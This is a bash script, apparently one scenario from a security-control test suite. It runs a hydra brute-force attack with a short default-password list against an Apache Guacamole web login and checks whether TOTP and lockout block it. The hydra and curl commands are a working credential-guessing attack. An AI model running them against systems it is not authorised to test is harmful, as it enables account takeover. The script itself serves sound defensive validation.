#!/usr/bin/env bash
# S10 — Guacamole web login brute force (hydra). Control: Guacamole TOTP + lockout.
# corp->guac:8080 is an ALLOWED path (fw1), so the login endpoint is reachable;
# the second factor is what stops the brute force. Expect: no auth token (no 200).
SCEN=S10; . "$(dirname "$0")/../_lib.sh"
echo "[$SCEN] hydra against the Guacamole token endpoint..."
RES=$(at "
  printf 'guacadmin\nadmin\npassword\nchangeme\nletmein\n' > /tmp/gpw.txt
  # Inspect a single response code first.
  curl -s -o /dev/null -w 'probe:%{http_code}\n' -m6 -d 'username=guacadmin&password=x' http://$GUAC:8080/guacamole/api/tokens 2>/dev/null
  hydra -l guacadmin -P /tmp/gpw.txt -t2 -f -o /tmp/g.out \
    $GUAC -s 8080 http-post-form '/guacamole/api/tokens:username=^USER^&password=^PASS^:F=403' 2>&1 | tail -4
  cat /tmp/g.out 2>/dev/null")
echo "$RES" | sed 's/^/  /'
echo "$RES" | grep -qE 'login:.*password:' && worked "Guacamole password accepted (no 2FA)"
blocked "no valid web token — TOTP second factor blocks the brute force"
